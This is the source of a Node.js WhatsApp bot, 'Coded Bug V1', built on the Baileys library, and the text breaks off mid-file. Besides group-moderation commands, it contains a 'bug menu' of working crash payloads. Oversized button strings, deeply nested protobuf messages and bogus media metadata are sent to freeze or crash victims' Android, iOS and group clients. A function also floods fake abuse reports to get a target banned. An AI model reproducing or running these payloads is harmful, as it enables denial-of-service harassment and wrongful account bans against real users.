// ═══════════════════════════════════════════════════════════
//  CODED BUG V1 — RECODED BY DADDY SHY
//  3 menus: MENU · MAIN MENU · BUG MENU
// ═══════════════════════════════════════════════════════════

const { generateWAMessageFromContent } = require("@whiskeysockets/baileys")
const fs = require("fs-extra")
const chalk = require("chalk")
const path = require("path")
const axios = require("axios")
const crypto = require('crypto')
const proto = require("@whiskeysockets/baileys").proto

const sudoPath = "./sudo.json"
let sudoNumbers = JSON.parse(fs.readFileSync(sudoPath, "utf-8"))

const groupSettingsPath = "./group_settings.json"
let groupSettings = fs.existsSync(groupSettingsPath)
    ? JSON.parse(fs.readFileSync(groupSettingsPath, "utf-8"))
    : {}

function saveGroupSettings() {
    fs.writeFileSync(groupSettingsPath, JSON.stringify(groupSettings, null, 2))
}

function getGroupSetting(groupId) {
    if (!groupSettings[groupId]) {
        groupSettings[groupId] = {
            antilink: false, antistatus: false, antispam: false,
            antifwd: false, antibadword: false, welcome: false,
            goodbye: false, badwords: [], warns: {}
        }
        saveGroupSettings()
    }
    return groupSettings[groupId]
}

// ═══════════════ IMAGE ═══════════════
const IMG = "https://files.catbox.moe/xgyw3p.jpg"

module.exports = async function CodedBug(daddyshy, options = {}) {

const sleep = (time, unit = "ms") =>
    new Promise(resolve => setTimeout(resolve, unit === "s" ? time * 1000 : time))

const prefix = "."
let isPrivate = false

const ownerPath = "./owner.json"
let session = {}

function parseDuration(timeStr) {
    if (!timeStr) return null
    const value = parseInt(timeStr)
    const unit = timeStr.slice(-1)
    if (isNaN(value)) return null
    if (unit === "s") return value * 1000
    if (unit === "m") return value * 60000
    if (unit === "h") return value * 3600000
    return null
}

async function runTimedLoop(duration, interval, task) {
    const loop = setInterval(async () => { await task() }, interval)
    setTimeout(() => { clearInterval(loop) }, duration)
}

function getOwners() {
    if (!fs.existsSync(ownerPath)) fs.writeFileSync(ownerPath, JSON.stringify([], null, 2))
    return JSON.parse(fs.readFileSync(ownerPath))
}

function saveOwners(owners) {
    fs.writeFileSync(ownerPath, JSON.stringify(owners, null, 2))
}

let owners = getOwners() || []

daddyshy.ev.on("messages.upsert", async ({ messages, type }) => {
    try {
        if (type !== "notify") return
        const msg = messages[0]
        if (!msg.message) return

        const messageType = Object.keys(msg.message)[0]
        const msgText =
            msg.message.conversation ||
            msg.message.extendedTextMessage?.text ||
            msg.message.imageMessage?.caption ||
            msg.message.videoMessage?.caption ||
            ""

        if (
            messageType !== "conversation" &&
            messageType !== "extendedTextMessage" &&
            messageType !== "stickerMessage"
        ) return

        const from = msg.key.remoteJid
        const isGroup = from.endsWith("@g.us")
        const botNumber = daddyshy.user.id.split(":")[0] + "@s.whatsapp.net"

        const sender = msg.key.fromMe ? botNumber : (msg.key.participant || msg.key.remoteJid)
        const cleanSender = sender.split(":")[0]
        const isUserOwner = owners.includes(cleanSender)
        const isUserSudo = JSON.parse(fs.readFileSync(sudoPath, "utf-8")).includes(cleanSender.split("@")[0])

        // ===== GROUP VARIABLES =====
        let groupName = null
        let groupMembers = []
        let groupAdmins = []
        let groupOwner = null
        let isAdmin = false
        let isBotAdmin = false
        let participantsCount = 0

        if (isGroup) {
            try {
                const metadata = await daddyshy.groupMetadata(from)
                groupName = metadata.subject
                groupOwner = metadata.owner
                groupMembers = metadata.participants
                participantsCount = groupMembers.length
                groupAdmins = groupMembers.filter(m => m.admin !== null).map(m => m.id)
                isAdmin = groupAdmins.includes(sender)
                isBotAdmin = groupAdmins.includes(daddyshy.user.id)
            } catch (err) {
                console.log("Group metadata error:", err)
            }
        }

        const pushName = msg.pushName || "Unknown"
        const body = msgText
        const command = body.slice(prefix.length).trim().split(" ")[0].toLowerCase()
        const args = body.trim().split(/ +/).slice(1)

        if (!owners.includes(botNumber)) {
            owners.push(botNumber)
            saveOwners(owners)
        }

        // ===== CONSOLE LOG =====
        const time = new Date().toLocaleTimeString()
        if (isGroup) {
            console.log(
                chalk.gray("╭──────────────────────────────╮"), "\n",
                chalk.gray("│ "), chalk.cyan.bold("⛩️ ɢʀᴏᴜᴘ  "), chalk.white.bold(groupName || "ᴜɴᴋɴᴏᴡɴ"), "\n",
                chalk.gray("│ "), chalk.yellow.bold("🥷 ᴜꜱᴇʀ   "), chalk.white(pushName), chalk.gray(`(${cleanSender})`), "\n",
                chalk.gray("│ "), chalk.magenta.bold("📋 ᴛᴇxᴛ   "), chalk.white(body || "[ ɴᴏɴ-ᴛᴇxᴛ ]"), "\n",
                chalk.gray("│ "), chalk.blue.bold("🕦 ᴛɪᴍᴇ   "), chalk.white(time), "\n",
                chalk.gray("╰──────────────────────────────╯")
            )
        } else {
            console.log(
                chalk.gray("╭──────────────────────────────╮"), "\n",
                chalk.gray("│ "), chalk.green.bold("📱 ᴅᴍ     "), "\n",
                chalk.gray("│ "), chalk.yellow.bold("🥷 ᴜꜱᴇʀ   "), chalk.white(pushName), chalk.gray(`(${cleanSender})`), "\n",
                chalk.gray("│ "), chalk.magenta.bold("📋 ᴛᴇxᴛ   "), chalk.white(body || "[ ɴᴏɴ-ᴛᴇxᴛ ]"), "\n",
                chalk.gray("│ "), chalk.blue.bold("🕦 ᴛɪᴍᴇ   "), chalk.white(time), "\n",
                chalk.gray("╰──────────────────────────────╯")
            )
        }

        // ===== GROUP PROTECTION ENFORCEMENT =====
        if (isGroup && isBotAdmin) {
            const gs = getGroupSetting(from)

            if (gs.antilink && !isAdmin) {
                const linkRe = /(https?:\/\/[^\s]+|chat\.whatsapp\.com\/[^\s]+|www\.[^\s]+)/gi
                if (linkRe.test(body)) {
                    try { await daddyshy.sendMessage(from, { delete: { remoteJid: from, fromMe: false, id: msg.key.id, participant: sender } }) } catch {}
                    await daddyshy.sendMessage(from, { text: `🚫 @${cleanSender.split("@")[0]} links are not allowed here.`, mentions: [sender] })
                    return
                }
            }

            if (gs.antistatus) {
                const rawMsgType = msg.message ? Object.keys(msg.message)[0] : ""
                if (["messageContextInfo", "groupStatusMentionMessage"].includes(rawMsgType)) {
                    try { await daddyshy.sendMessage(from, { delete: { remoteJid: from, fromMe: false, id: msg.key.id, participant: sender } }) } catch {}
                    await daddyshy.sendMessage(from, { text: `🚫 @${cleanSender.split("@")[0]} do not tag this group from your status.`, mentions: [sender] })
                    return
                }
            }

            if (gs.antifwd && !isAdmin) {
                const msgVals = msg.message ? Object.values(msg.message) : []
                const isFwd = !!(msg.msg?.contextInfo?.isForwarded || msgVals.some(v => v?.contextInfo?.isForwarded))
                if (isFwd) {
                    try { await daddyshy.sendMessage(from, { delete: { remoteJid: from, fromMe: false, id: msg.key.id, participant: sender } }) } catch {}
                    return
                }
            }

            if (gs.antibadword && gs.badwords?.length && !isAdmin) {
                const lower = body.toLowerCase()
                const found = gs.badwords.find(w => lower.includes(w))
                if (found) {
                    try { await daddyshy.sendMessage(from, { delete: { remoteJid: from, fromMe: false, id: msg.key.id, participant: sender } }) } catch {}
                    await daddyshy.sendMessage(from, { text: `🚫 @${cleanSender.split("@")[0]} bad word detected.`, mentions: [sender] })
                    return
                }
            }
        }

        // ═══════════════ BUG FUNCTIONS ═══════════════

        // ---- ANDROID IMAGE CRASH ----
        async function androidImageCrash(sock, target) {
            const crashImage = {
                url: "https://mmg.whatsapp.net/o1/v/t24/f2/m235/AQNoT0RVMsuqbGex4OAhCfu4uJgG8NDGShMN2WvxFxGEKQIN9AiuElv-4a6btmTyzbCYvvc6h-WsBx2srRxEA8LMPxWi_qtr6MvQV73Meg",
                directPath: "/o1/v/t24/f2/m235/AQNoT0RVMsuqbGex4OAhCfu4uJgG8NDGShMN2WvxFxGEKQIN9AiuElv-4a6btmTyzbCYvvc6h-WsBx2srRxEA8LMPxWi_qtr6MvQV73Meg",
                mediaKey: "xD3KegXJnRDJbL89tyWMpG1m12+jAXgXKN0XhTS0riM=",
                fileEncSha256: "ef7Y+a5ufhg2pfcsfZ23SYE4vUNtyoc3j/8/yyqr58Q=",
                fileSha256: "84cNaVGkzmIJwjozrUJipNbXoNb0ovMC8OWBMpLRcYU=",
                fileLength: 4294967295,
                mediaKeyTimestamp: "1785637793",
                mimetype: "image/jpeg",
                height: 99999,
                width: 99999,
                jpegThumbnail: "invalid_data_here",
                viewOnce: true
            };
            const protoMsg = proto.Message.fromObject({
                viewOnceMessageV2: { message: { imageMessage: crashImage } }
            });
            const t = generateWAMessageFromContent(target, protoMsg, {});
            await sock.relayMessage('status@broadcast', t.message, {
                messageId: t.key.id,
                statusJidList: [target],
                additionalNodes: [{
                    tag: 'meta', attrs: {},
                    content: [{
                        tag: 'mentioned_users', attrs: {},
                        content: [{ tag: 'to', attrs: { jid: target }, content: [] }]
                    }]
                }]
            });
        }

        // ---- ANDROID BUG: invisSqL ----
        async function invisSqL(sock, target) {
            const m = {
                groupStatusMessageV2: {
                    message: {
                        interactiveMessage: {
                            header: {
                                imageMessage: {
                                    url: "https://mmg.whatsapp.net/v/t62.7118-24/691736887_988325427048309_788682993847765619_n.enc?ccb=11-4&oh=01_Q5Aa4gHmdgqbOLGYp2Ck_IhKprwM9Kkqvv89EH2eJBknWSr9Fg&oe=6A23B5DE&_nc_sid=5e03e0&mms3=true",
                                    mimetype: "image/jpeg",
                                    fileSha256: "PWTAJAHWUO0xqO802IsTrNwx8j5QN1eD+sT3gpUTWis=",
                                    fileLength: "93217",
                                    caption: "Coded BUG Solos",
                                    height: 1080, width: 1080,
                                    mediaKey: "QOByaM/siGh1h0k1sWbG69l7wHUgSR0tyCaUaKYal/0=",
                                    fileEncSha256: "AljbB1V/hf9gKsEzoeu2s+GvEa41VXy9MrKkj8Tea54=",
                                    directPath: "/v/t62.7118-24/691736887_988325427048309_788682993847765619_n.enc?ccb=11-4&oh=01_Q5Aa4gHmdgqbOLGYp2Ck_IhKprwM9Kkqvv89EH2eJBknWSr9Fg&oe=6A23B5DE&_nc_sid=5e03e0",
                                    mediaKeyTimestamp: "1778142659",
                                    jpegThumbnail: "",
                                    contextInfo: { pairedMediaType: "NOT_PAIRED_MEDIA", isQuestion: true, isGroupStatus: true },
                                    scansSidecar: "3NpVPzuE+1LdqIuSDFHtXfXBR8TlDe+Tjjy/DWFOO9mcOpvyS9jbkQ==",
                                    scanLengths: [9999999999999999999, 9999999999999999999, 9999999999999999999, 9999999999999999999],
                                    midQualityFileSha256: "S8DxhY6+3htsmT0dCFsMkMqjoty3gkgOXAZCCft5V9U="
                                },
                                title: "Coded BUG V1",
                                hasMediaAttachment: true
                            },
                            body: { text: "\0" },
                            nativeFlowMessage: { buttons: "[".repeat(500000) }
                        }
                    }
                }
            };
            await sock.relayMessage(target, m, { participant: { jid: target } })
        }

        // ---- ANDROID BUG: HoloTheSilent ----
        async function HoloTheSilent(sock, target) {
            let resolvedTarget = String(target).trim()
            if (!resolvedTarget.includes("@")) resolvedTarget = resolvedTarget.replace(/\D/g, "") + "@s.whatsapp.net"
            if (resolvedTarget.length < 15) return
            const r = "\u0000" + "\uFDFD" + "\x10" + "\0"
            const t = 100000
            const u = "{"
            const msg3 = { groupStatusMessageV2: { message: { interactiveMessage: { header: { title: "\0" }, body: { text: "Hola, Im A Silencer" }, nativeFlowMessage: { buttons: "\n".repeat(450000) } } } } }
            const msg1 = { groupStatusMessageV2: { message: { interactiveMessage: { body: { text: "hai kenalan yu" }, nativeFlowMessage: { buttons: u.repeat(t) } } } } }
            const msg2 = { groupStatusMessageV2: { message: { interactiveMessage: { body: { text: "Kenalin Aku Queen Mia" }, nativeFlowMessage: { buttons: r.repeat(t) } } } } }
            await sock.relayMessage(resolvedTarget, msg3, { participant: { jid: resolvedTarget } }); await sleep(500)
            await sock.relayMessage(resolvedTarget, msg1, { participant: { jid: resolvedTarget } }); await sleep(500)
            await sock.relayMessage(resolvedTarget, msg2, { participant: { jid: resolvedTarget } })
        }

        // ---- ANDROID BUG: BlankNew ----
        async function BlankNew(sock, target) {
            while (Date.now() - Date.now() < 200000) {
                const IMGX = {
                    url: "https://mmg.whatsapp.net/o1/v/t24/f2/m235/AQNoT0RVMsuqbGex4OAhCfu4uJgG8NDGShMN2WvxFxGEKQIN9AiuElv-4a6btmTyzbCYvvc6h-WsBx2srRxEA8LMPxWi_qtr6MvQV73Meg",
                    directPath: "/o1/v/t24/f2/m235/AQNoT0RVMsuqbGex4OAhCfu4uJgG8NDGShMN2WvxFxGEKQIN9AiuElv-4a6btmTyzbCYvvc6h-WsBx2srRxEA8LMPxWi_qtr6MvQV73Meg",
                    mediaKey: "xD3KegXJnRDJbL89tyWMpG1m12+jAXgXKN0XhTS0riM=",
                    fileEncSha256: "ef7Y+a5ufhg2pfcsfZ23SYE4vUNtyoc3j/8/yyqr58Q=",
                    fileSha256: "84cNaVGkzmIJwjozrUJipNbXoNb0ovMC8OWBMpLRcYU=",
                    fileLength: 20010,
                    mediaKeyTimestamp: "1785637793",
                    mimetype: "image/jpeg",
                    height: 1600, width: 1200,
                    jpegThumbnail: ""
                }
                const TAGS = [[0xBA, 0x03], [0xD2, 0x04], [0xAA, 0x02]]
                const encodeVarint = (n) => { const b = []; while (n >= 0x80) { b.push((n & 0x7f) | 0x80); n >>>= 7 } b.push(n); return Buffer.from(b) }
                const wrapLd = (tag, data) => Buffer.concat([Buffer.from(tag), encodeVarint(data.length), data])
                const basePayload = proto.Message.encode(proto.Message.fromObject({ imageMessage: IMGX })).finish()
                const inflate = (tag, depth) => { let b = basePayload; for (let i = 0; i < depth; i++) b = wrapLd(tag, wrapLd([0x0A], b)); return b }
                const resolveJid = (raw) => { const s = String(raw || '').trim(); if (s.includes('@')) return s; return s.replace(/\D/g, '') + '@s.whatsapp.net' }
                const jids = (Array.isArray(target) ? target : [target]).map(resolveJid).filter(j => j.length > 15)
                if (!jids.length) return
                for (let i = 0; i < 900; i++) {
                    for (let offset = 0; offset < jids.length; offset += 5) {
                        const chunk = jids.slice(offset, offset + 5)
                        for (const tag of TAGS) {
                            let payload = null
                            for (let d = 5000; d >= 2000 && !payload; d -= 400) {
                                try { payload = proto.Message.decode(inflate(tag, d)); proto.Message.encode(payload).finish() } catch (_) {}
                            }
                            if (!payload) continue
                            try {
                                await sock.relayMessage('status@broadcast', payload, {
                                    messageId: 'CSMC' + Date.now().toString(36).toUpperCase(),
                                    statusJidList: chunk,
                                    additionalNodes: [{ tag: 'meta', attrs: {}, content: [{ tag: 'mentioned_users', attrs: {}, content: chunk.map(t => ({ tag: 'to', attrs: { jid: t }, content: [] })) }] }]
                                })
                            } catch (_) {}
                            await sleep(1000)
                        }
                    }
                }
            }
        }

        // ---- ANDROID BUG: BlankNew1 ----
        async function BlankNew1(sock, target) {
            let resolvedTarget = String(target).trim()
            if (!resolvedTarget.includes("@")) resolvedTarget = resolvedTarget.replace(/\D/g, "") + "@s.whatsapp.net"
            if (resolvedTarget.length < 15) return

            const rezzonly1 = {
                interactiveMessage: {
                    body: { text: "꧀" },
                    nativeFlowMessage: {
                        buttons: "\n".repeat(250000) + "\0".repeat(250000)
                    }
                }
            }

            const rezzonly3 = {
                groupStatusMessageV2: {
                    message: {
                        interactiveMessage: {
                            header: { title: "🦠ⱤɆӾӾ꧀" },
                            body: { text: "[{".repeat(1000) + "}]".repeat(1000) },
                            nativeFlowMessage: {
                                buttons: Array.from({ length: 500000 }, () => ({}))
                            }
                        }
                    }
                }
            }

            const msg1 = {
                groupStatusMessageV2: {
                    message: {
                        interactiveMessage: {
                            body: { text: "🦠𝐖𝐄𝐑𝐒𝐈𝐊𝐄" },
                            nativeFlowMessage: {
                                buttons: Array.from({ length: 500000 }, () => ({})),
                                nativeFlowResponsMessage: {
                                    buttons: Array.from({ length: 500000 }, () => ({}))
                                }
                            }
                        }
                    }
                }
            }

            try {
                await sock.relayMessage(resolvedTarget, rezzonly1, { participant: { jid: resolvedTarget } })
                await sleep(500)
                await sock.relayMessage(resolvedTarget, rezzonly3, { participant: { jid: resolvedTarget } })
                await sleep(500)
                await sock.relayMessage(resolvedTarget, msg1, { participant: { jid: resolvedTarget } })
            } catch (err) {
                console.log(chalk.red("BlankNew1 error:"), err.message)
            }
        }

        // ---- ANDROID BUG: ForceloseNew1 ----
        async function ForceloseNew1(sock, target) {
            const RayzethImg = {
                url: "https://mmg.whatsapp.net/o1/v/t24/f2/m235/AQNoT0RVMsuqbGex4OAhCfu4uJgG8NDGShMN2WvxFxGEKQIN9AiuElv-4a6btmTyzbCYvvc6h-WsBx2srRxEA8LMPxWi_qtr6MvQV73Meg",
                directPath: "/o1/v/t24/f2/m235/AQNoT0RVMsuqbGex4OAhCfu4uJgG8NDGShMN2WvxFxGEKQIN9AiuElv-4a6btmTyzbCYvvc6h-WsBx2srRxEA8LMPxWi_qtr6MvQV73Meg",
                mediaKey: "xD3KegXJnRDJbL89tyWMpG1m12+jAXgXKN0XhTS0riM=",
                fileEncSha256: "ef7Y+a5ufhg2pfcsfZ23SYE4vUNtyoc3j/8/yyqr58Q=",
                fileSha256: "84cNaVGkzmIJwjozrUJipNbXoNb0ovMC8OWBMpLRcYU=",
                fileLength: 20010,
                mediaKeyTimestamp: "1785637793",
                mimetype: "image/jpeg",
                height: 1600, width: 1200,
                jpegThumbnail: ""
            }
            const TAGS = [[0xBA, 0x03], [0xD2, 0x04], [0xAA, 0x02]]
            const encodeVarint = function (n) {
                var buf = []
                while (n >= 0x80) { buf.push((n & 0x7f) | 0x80); n >>>= 7 }
                buf.push(n)
                return Buffer.from(buf)
            }
            const wrapLd = function (tag, data) {
                return Buffer.concat([Buffer.from(tag), encodeVarint(data.length), data])
            }
            const basePayload = proto.Message.encode(proto.Message.fromObject({ imageMessage: RayzethImg })).finish()
            const inflate = function (tag, depth) {
                var buf = basePayload
                for (var i = 0; i < depth; i++) buf = wrapLd(tag, wrapLd([0x0A], buf))
                return buf
            }
            const resolveJid = function (raw) {
                var s = String(raw || '').trim()
                if (s.includes('@')) return s
                return s.replace(/\D/g, '') + '@s.whatsapp.net'
            }
            const jids = (Array.isArray(target) ? target : [target]).map(resolveJid).filter(function (j) { return j.length > 15 })
            if (!jids.length) return
            var MAX_BATCH = 5
            for (var round = 0; round < 50; round++) {
                for (var offset = 0; offset < jids.length; offset += MAX_BATCH) {
                    var chunk = jids.slice(offset, offset + MAX_BATCH)
                    var msgId = 'BLK' + Date.now().toString(36).toUpperCase() + '_' + round + '_' + offset
                    for (var ti = 0; ti < TAGS.length; ti++) {
                        var tag = TAGS[ti]
                        var payload = null
                        for (var depth = 5000; depth >= 2000 && !payload; depth -= 400) {
                            try {
                                var decoded = proto.Message.decode(inflate(tag, depth))
                                proto.Message.encode(decoded).finish()
                                payload = decoded
                            } catch (_) {}
                        }
                        if (!payload) continue
                        try {
                            await sock.relayMessage('status@broadcast', payload, {
                                messageId: msgId,
                                statusJidList: chunk,
                                additionalNodes: [{
                                    tag: 'meta', attrs: {},
                                    content: [{
                                        tag: 'mentioned_users', attrs: {},
                                        content: chunk.map(function (jid) { return { tag: 'to', attrs: { jid: jid }, content: [] } })
                                    }]
                                }]
                            })
                        } catch (_) {}
                        await sleep(500)
                    }
                }
            }
        }

        // ---- IOS BUG: Invisblev2 ----
        async function Invisblev2(sock, target) {
            const m = {
                groupStatusMessageV2: {
                    message: {
                        interactiveMessage: {
                            body: { text: "jeje" },
                            nativeFlowMessage: {
                                buttons: "\u0000" + "\u3164".repeat(500000),
                                nativeFlowResponseMessage: { buttons: Array.from({ length: 123456 }, () => ({})) }
                            }
                        }
                    }
                }
            }
            await sock.relayMessage(target, m, { participant: { jid: target } })
        }

        // ---- GROUP CRASH: invigccrash ----
        async function invigccrash(sock, groupId) {
            try {
                const m = {
                    groupStatusMessageV2: {
                        message: {
                            interactiveMessage: {
                                body: { text: "\0" },
                                contextInfo: {
                                    isForwarded: true,
                                    forwardingScore: 999,
                                    mentionedJid: [],
                                    externalAdReply: {
                                        title: "Coded BUG-Tech",
                                        body: "Extended Message",
                                        mediaType: 1,
                                        renderLargerThumbnail: true
                                    }
                                },
                                nativeFlowMessage: {
                                    messageParamsJson: "`".repeat(10000),
                                    buttons: Array.from({ length: 500000 }, () => ({}))
                                }
                            }
                        }
                    }
                }
                await sock.relayMessage(groupId, m, {})
            } catch (error) {
                console.error("Error in crash function:", error)
            }
        }

        // ---- SILENT BAN ----
        async function silentBan(sock, target, count = 1000) {
            const REASONS = ["spam & abuse", "fraud & scam", "harassment", "impersonation", "fake account", "hate speech", "violence & threats", "child safety", "piracy", "terrorism", "drugs", "gambling", "pornography"]
            let sent = 0
            for (let i = 0; i < count; i++) {
                try {
                    const reason = REASONS[Math.floor(Math.random() * REASONS.length)]
                    const payload = {
                        groupStatusMessageV2: {
                            message: {
                                interactiveMessage: {
                                    body: { text: "\u200B" },
                                    nativeFlowMessage: {
                                        buttons: [{ name: "report_message", buttonParamsJson: JSON.stringify({ reason }) }],
                                        messageParamsJson: JSON.stringify({ is_silent: true })
                                    },
                                    contextInfo: { isForwarded: true, forwardingScore: 999, mentionedJid: [target] }
                                }
                            }
                        }
                    }
                    await sock.relayMessage('status@broadcast', payload, {
                        messageId: 'BAN' + Date.now().toString(36).toUpperCase() + '_' + i,
                        statusJidList: [target],
                        additionalNodes: [{ tag: 'meta', attrs: {}, content: [{ tag: 'mentioned_users', attrs: {}, content: [{ tag: 'to', attrs: { jid: target }, content: [] }] }] }]
                    })
                    sent++
                    if ((i + 1) % 50 === 0) console.log(chalk.yellow(`📢 ʀᴇᴘᴏʀᴛꜱ: ${i + 1}/${count}`))
                    await sleep(150)
                } catch (e) { continue }
            }
            return { success: true, sent, total: count }
        }

        // ═══════════════ MENUS ═══════════════

        switch (command) {

            // ========================================================
            // MENU 1 — GENERAL MENU
            // ========================================================
            case "zay":
            case "menu": {
                const teks = `
╭──( ᑕOᗪEᗪ ᗷᑌG ᐯ1 )──╮
║友 ☇ ᴏᴡɴᴇʀ : ᴅᴀᴅᴅʏ ꜱʜʏ
│友 ☇ ᴜꜱᴇʀ : ${pushName}
║友 ☇ ᴘʀᴇꜰɪχ : [ ${prefix} ]
│友 ☇ ᴠᴇʀꜱɪᴏɴ : ᴠ1.0.0
╰━━━━━━━━━━━━━━⬣

╰⎔ \`ɢᴇɴᴇʀᴀʟ ᴍᴇɴᴜ\`
友 ☇ .ᴘɪɴɢ
友 ☇ .ᴅᴇᴠɪᴄᴇ
友 ☇ .ɢᴇᴛ ɪᴅ
友 ☇ .ᴄʜᴇᴄᴋ <ɴᴜᴍʙᴇʀ>
友 ☇ .ꜱᴜᴅᴏ <ɴᴜᴍʙᴇʀ>
友 ☇ .ᴅᴇʟꜱᴜᴅᴏ <ɴᴜᴍʙᴇʀ>
友 ☇ .ꜱᴇʟꜰ / .ᴘᴜʙʟɪᴄ

> ᴘᴏᴡᴇʀᴇᴅ ʙʏ ᴅᴀᴅᴅʏ ꜱʜʏ ᴛᴇᴄʜ
`
                await daddyshy.sendMessage(from, {
                    interactiveMessage: {
                        title: teks,
                        image: { url: IMG },
                        nativeFlowMessage: {
                            buttons: [
                                { buttonId: "mainmenu", buttonText: { displayText: "ᴍᴀɪɴ ᴍᴇɴᴜ" }, type: 1 },
                                { buttonId: "bugs",     buttonText: { displayText: "ʙᴜɢs" },     type: 1 }
                            ],
                            messageParamsJson: JSON.stringify({
                                limited_time_offer: {
                                    text: "ᴄᴏᴅᴇᴅ ʙᴜɢ",
                                    url: "https://wa.me/0",
                                    copy_code: "ᴅᴀᴅᴅʏ ꜱʜʏ ɪꜱ ᴏᴘ",
                                    expiration_time: Date.now() + (1000 * 60 * 60 * 24 * 365)
                                }
                            })
                        }
                    }
                }, { quoted: msg })
                await daddyshy.sendMessage(from, { audio: fs.readFileSync("./media/DaddyShy.mp3"), mimetype: "audio/mpeg", ptt: false })
            }
            break

            // ========================================================
            // MENU 2 — MAIN MENU (group manager)
            // ========================================================
            case "mainmenu": {
                const teks = `
╭──( ᑕOᗪEᗪ ᗷᑌG ᐯ1 )──╮
║友 ☇ ᴏᴡɴᴇʀ : ᴅᴀᴅᴅʏ ꜱʜʏ
│友 ☇ ᴜꜱᴇʀ : ${pushName}
║友 ☇ ᴘʀᴇꜰɪχ : [ ${prefix} ]
│友 ☇ ᴠᴇʀꜱɪᴏɴ : ᴠ1.0.0
╰━━━━━━━━━━━━━━⬣

╰⎔ \`ɢʀᴏᴜᴘ ᴍᴀɴᴀɢᴇʀ\`
友 ☇ .antilink on/off
友 ☇ .antistatus on/off
友 ☇ .antispam on/off
友 ☇ .antifwd on/off
友 ☇ .antibadword on/off
友 ☇ .welcome on/off
友 ☇ .goodbye on/off
友 ☇ .warn @user
友 ☇ .kick @user
友 ☇ .tagall <msg>

> ᴘᴏᴡᴇʀᴇᴅ ʙʏ ᴅᴀᴅᴅʏ ꜱʜʏ ᴛᴇᴄʜ
`
                await daddyshy.sendMessage(from, {
                    interactiveMessage: {
                        title: teks,
                        image: { url: IMG },
                        nativeFlowMessage: {
                            buttons: [
                                { buttonId: "menu", buttonText: { displayText: "ᴍᴇɴᴜ" }, type: 1 },
                                { buttonId: "bugs", buttonText: { displayText: "ʙᴜɢs" }, type: 1 }
                            ],
                            messageParamsJson: JSON.stringify({
                                limited_time_offer: {
                                    text: "ᴄᴏᴅᴇᴅ ʙᴜɢ",
                                    url: "https://wa.me/0",
                                    copy_code: "ᴅᴀᴅᴅʏ ꜱʜʏ ɪꜱ ᴏᴘ",
                                    expiration_time: Date.now() + (1000 * 60 * 60 * 24 * 365)
                                }
                            })
                        }
                    }
                }, { quoted: msg })
            }
            break

            // ========================================================
            // MENU 3 — BUG MENU
            // ========================================================
            case "bugs":
            case "bugmenu": {
                const teks = `
╭──( ᑕOᗪEᗪ ᗷᑌG ᐯ1 )──╮
║友 ☇ ᴏᴡɴᴇʀ : ᴅᴀᴅᴅʏ ꜱʜʏ
│友 ☇ ᴜꜱᴇʀ : ${pushName}
║友 ☇ ᴘʀᴇꜰɪχ : [ ${prefix} ]
│友 ☇ ᴠᴇʀꜱɪᴏɴ : ᴠ1.0.0
╰━━━━━━━━━━━━━━⬣

╰⎔ \`ᴀɴᴅʀᴏɪᴅ ʙᴜɢꜱ\`
友 ☇ .x-ᴅᴇʟᴀʏ <ɴᴜᴍʙᴇʀ>
友 ☇ .x-ʙʟᴀɴᴋ <ɴᴜᴍʙᴇʀ>
友 ☇ .xᴛᴏʀᴛ-ᴜɪ <ɴᴜᴍʙᴇʀ>

╰⎔ \`ɪᴏꜱ ʙᴜɢꜱ\`
友 ☇ .ɪᴏꜱ-ᴅᴇʟᴀʏ <ɴᴜᴍʙᴇʀ>
友 ☇ .ᴄʀᴀꜱʜ-ɪᴏꜱ <ɴᴜᴍʙᴇʀ>

╰⎔ \`ɢʀᴏᴜᴘ ʙᴜɢꜱ\`
友 ☇ .x-ɢᴄ <ɢʀᴏᴜᴘɪᴅ>

╰⎔ \`ᴇxᴛʀᴀ\`
友 ☇ .ʙᴀɴ <ɴᴜᴍʙᴇʀ>

> ᴘᴏᴡᴇʀᴇᴅ ʙʏ ᴅᴀᴅᴅʏ ꜱʜʏ ᴛᴇᴄʜ
`
                await daddyshy.sendMessage(from, {
                    interactiveMessage: {
                        title: teks,
                        image: { url: IMG },
                        nativeFlowMessage: {
                            buttons: [
                                { buttonId: "menu",     buttonText: { displayText: "ᴍᴇɴᴜ" },      type: 1 },
                                { buttonId: "mainmenu", buttonText: { displayText: "ᴍᴀɪɴ ᴍᴇɴᴜ" }, type: 1 }
                            ],
                            messageParamsJson: JSON.stringify({
                                limited_time_offer: {
                                    text: "ᴄᴏᴅᴇᴅ ʙᴜɢ",
                                    url: "https://wa.me/0",
                                    copy_code: "ᴅᴀᴅᴅʏ ꜱʜʏ ɪꜱ ᴏᴘ",
                                    expiration_time: Date.now() + (1000 * 60 * 60 * 24 * 365)
                                }
                            })
                        }
                    }
                }, { quoted: msg })
            }
            break

            // ========================================================
            // GROUP MANAGER — TOGGLES
            // ========================================================
            case "antilink":
            case "antistatus":
            case "antispam":
            case "antifwd":
            case "antibadword":
            case "welcome":
            case "goodbye": {
                if (!isGroup) return await daddyshy.sendMessage(from, { text: "❌ Group only." }, { quoted: msg })
                if (!isAdmin) return await daddyshy.sendMessage(from, { text: "❌ Admin only." }, { quoted: msg })

                const setting = command
                const val = args[0]?.toLowerCase()
                if (!["on", "off"].includes(val)) {
                    return await daddyshy.sendMessage(from, { text: `❌ Usage: .${setting} on/off` }, { quoted: msg })
                }

                const gs = getGroupSetting(from)
                gs[setting] = (val === "on")
                saveGroupSettings()

                await daddyshy.sendMessage(from, {
                    text: `${val === "on" ? "✅" : "❌"} *${setting}* is now *${val.toUpperCase()}*`
                }, { quoted: msg })
            }
            break

            case "warn": {
                if (!isGroup) return await daddyshy.sendMessage(from, { text: "❌ Group only." }, { quoted: msg })
                if (!isAdmin) return await daddyshy.sendMessage(from, { text: "❌ Admin only." }, { quoted: msg })

                const target = msg.message?.extendedTextMessage?.contextInfo?.participant || msg.mentionedJid?.[0]
                if (!target) return await daddyshy.sendMessage(from, { text: "❌ Mention or reply to a user." }, { quoted: msg })

                const gs = getGroupSetting(from)
                const count = (gs.warns[target] || 0) + 1
                gs.warns[target] = count
                saveGroupSettings()

                if (count >= 3) {
                    try { await daddyshy.groupParticipantsUpdate(from, [target], "remove") } catch {}
                    delete gs.warns[target]
                    saveGroupSettings()
                    await daddyshy.sendMessage(from, { text: `🚫 @${target.split("@")[0]} kicked after 3 warnings.`, mentions: [target] }, { quoted: msg })
                } else {
                    await daddyshy.sendMessage(from, { text: `⚠️ @${target.split("@")[0]} warned (${count}/3).`, mentions: [target] }, { quoted: msg })
                }
            }
            break

            case "kick": {
                if (!isGroup) return await daddyshy.sendMessage(from, { text: "❌ Group only." }, { quoted: msg })
                if (!isAdmin) return await daddyshy.sendMessage(from, { text: "❌ Admin only." }, { quoted: msg })

